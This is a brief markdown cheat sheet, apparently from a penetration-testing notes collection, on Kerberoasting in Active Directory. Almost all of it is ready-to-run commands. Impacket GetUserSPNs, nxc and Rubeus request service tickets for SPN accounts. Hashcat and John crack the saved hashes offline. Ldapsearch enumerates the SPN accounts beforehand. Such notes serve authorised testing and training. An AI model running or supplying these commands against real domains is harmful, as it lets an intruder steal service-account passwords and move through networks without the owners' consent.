# Kerberoasting

Back to [Initial Attacks](README.md) | Related: [Username and Password](../ad/username-and-password.md)

Any valid domain account can request service tickets for accounts with an SPN. The ticket is encrypted with the service account password hash.

## Linux

```bash
impacket-GetUserSPNs '<DOMAIN>/<USERNAME>' \
  -dc-ip <DC_IP> -request -outputfile <KERBEROAST_OUTPUT>
```

```bash
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --kerberoasting <KERBEROAST_OUTPUT>
```

## Windows

```powershell
.\Rubeus.exe kerberoast /outfile:<KERBEROAST_OUTPUT>
```

## Crack

```bash
hashcat -m 13100 <KERBEROAST_OUTPUT> <WORDLIST> -r <RULE_FILE>
john --format=krb5tgs --wordlist=<WORDLIST> <KERBEROAST_OUTPUT>
```

## Enumerate First

```bash
ldapsearch -x -H ldap://<DC_IP> \
  -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' \
  '(servicePrincipalName=*)' sAMAccountName servicePrincipalName
```

See [LDAP](../services/ldap.md) for more filter examples.
